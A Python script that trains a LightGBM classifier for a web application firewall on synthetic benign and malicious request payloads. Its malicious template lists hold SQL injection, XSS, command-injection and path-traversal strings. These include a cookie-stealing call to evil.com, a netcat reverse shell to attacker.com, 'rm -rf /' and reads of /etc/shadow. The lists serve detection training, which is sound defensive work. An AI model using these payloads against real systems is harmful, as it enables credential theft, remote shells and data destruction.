"""
Trains a small replacement model for ml_model.pkl.

The original model (trained on a different dataset shape with non-empty
GET/POST fields) predicted "malicious" for almost every input once GET/POST
were empty - which is how the app actually calls it (the whole payload is
passed as the "URI" and GET/POST are always ""). This script generates a
synthetic dataset that matches that real usage pattern and trains a small
LightGBM classifier on the same 8 features used by preprocessor.py.

Run from the project root:
    python -m src.hybrid_waf.models.train_model
"""

import os
import random
import string
import urllib.parse

import joblib
import pandas as pd
from lightgbm import LGBMClassifier
from sklearn.model_selection import train_test_split

from src.hybrid_waf.utils.preprocessor import extract_features

random.seed(42)

FEATURE_NAMES = [
    "URI_Length", "GET_Length", "POST_Length",
    "URI_Entropy", "GET_Entropy", "POST_Entropy",
    "Numeric_Text_Ratio", "Special_Char_Count",
]

WORDS = [
    "hello", "world", "search", "query", "product", "user", "profile",
    "settings", "dashboard", "report", "invoice", "checkout", "cart",
    "login", "logout", "session", "category", "electronics", "books",
    "page", "article", "comment", "message", "name", "email", "phone",
    "address", "city", "country", "order", "status", "summary", "data",
]


def random_safe_payload() -> str:
    choice = random.randint(0, 4)

    if choice == 0:
        # A short natural-language phrase.
        n = random.randint(2, 6)
        return " ".join(random.choices(WORDS, k=n))

    if choice == 1:
        # Form-data style key=value pairs.
        n = random.randint(1, 4)
        pairs = []
        for _ in range(n):
            key = random.choice(WORDS)
            value = "".join(random.choices(string.ascii_lowercase + string.digits, k=random.randint(3, 10)))
            pairs.append(f"{key}={value}")
        return "&".join(pairs)

    if choice == 2:
        # URL path with query string.
        depth = random.randint(1, 3)
        path = "/" + "/".join(random.choices(WORDS, k=depth))
        if random.random() < 0.6:
            param = random.choice(WORDS)
            value = random.choice(WORDS + [str(random.randint(1, 9999))])
            path += f"?{param}={value}"
        return path

    if choice == 3:
        # Simple JSON body.
        key1, key2 = random.sample(WORDS, 2)
        return f'{{"{key1}": "{random.choice(WORDS)}", "{key2}": {random.randint(1, 999)}}}'

    # Plain number / id-like value.
    return str(random.randint(1, 999999))


SQLI_TEMPLATES = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "admin'--",
    "1' OR 1=1--",
    "' OR 1=1#",
    "UNION SELECT username,password FROM users",
    "1 UNION SELECT null,null,null--",
    "'; DROP TABLE users;--",
    "' AND 1=CONVERT(int,(SELECT @@version))--",
    "' OR sleep(5)--",
    "' UNION ALL SELECT NULL,NULL,version()--",
    "1' AND '1'='1",
]

XSS_TEMPLATES = [
    "<script>alert(1)</script>",
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "javascript:alert(document.cookie)",
    "<body onload=alert('XSS')>",
    "'\"><script>alert(1)</script>",
    "<img src=x onerror=fetch('//evil.com?c='+document.cookie)>",
]

CMD_TEMPLATES = [
    "; whoami",
    "&& ls -la",
    "| cat /etc/passwd",
    "; cat /etc/shadow",
    "`id`",
    "$(whoami)",
    "test && rm -rf /",
    "8.8.8.8; nc -e /bin/sh attacker.com 4444",
]

PATH_TRAVERSAL_TEMPLATES = [
    "../../etc/passwd",
    "../../../etc/shadow",
    "..\\..\\windows\\system32\\config\\sam",
    "../../../../boot.ini",
    "....//....//etc/passwd",
]


def random_malicious_payload() -> str:
    choice = random.randint(0, 5)

    if choice == 0:
        return random.choice(SQLI_TEMPLATES)

    if choice == 1:
        return random.choice(XSS_TEMPLATES)

    if choice == 2:
        return random.choice(CMD_TEMPLATES)

    if choice == 3:
        return random.choice(PATH_TRAVERSAL_TEMPLATES)

    if choice == 4:
        # URL-encoded version of an SQLi/XSS payload.
        base = random.choice(SQLI_TEMPLATES + XSS_TEMPLATES)
        return urllib.parse.quote(base, safe="")

    # Long "fuzzing" style junk with lots of special characters.
    length = random.randint(150, 400)
    chars = string.ascii_uppercase + "!@#%^&*()_+={}[]|\\/<>"
    return "".join(random.choices(chars, k=length))


def build_dataset(n_per_class: int = 600) -> pd.DataFrame:
    rows = []

    for _ in range(n_per_class):
        payload = random_safe_payload()
        features = extract_features(payload, "", "")
        rows.append(features + [0])

    for _ in range(n_per_class):
        payload = random_malicious_payload()
        features = extract_features(payload, "", "")
        rows.append(features + [1])

    return pd.DataFrame(rows, columns=FEATURE_NAMES + ["label"])


def main():
    df = build_dataset()
    X = df[FEATURE_NAMES]
    y = df["label"]

    X_train, X_test, y_train, y_test = train_test_split(
        X, y, test_size=0.2, random_state=42, stratify=y
    )

    model = LGBMClassifier(n_estimators=100, max_depth=5, random_state=42, verbose=-1)
    model.fit(X_train, y_train)

    accuracy = model.score(X_test, y_test)
    print(f"Validation accuracy: {accuracy:.3f}")

    model_dir = os.path.dirname(__file__)
    old_path = os.path.join(model_dir, "ml_model.pkl")
    backup_path = os.path.join(model_dir, "ml_model_old.pkl")
    new_path = os.path.join(model_dir, "ml_model.pkl")

    if os.path.exists(old_path) and not os.path.exists(backup_path):
        os.replace(old_path, backup_path)
        print(f"Backed up previous model to {backup_path}")

    joblib.dump(model, new_path)
    print(f"Saved new model to {new_path}")


if __name__ == "__main__":
    main()
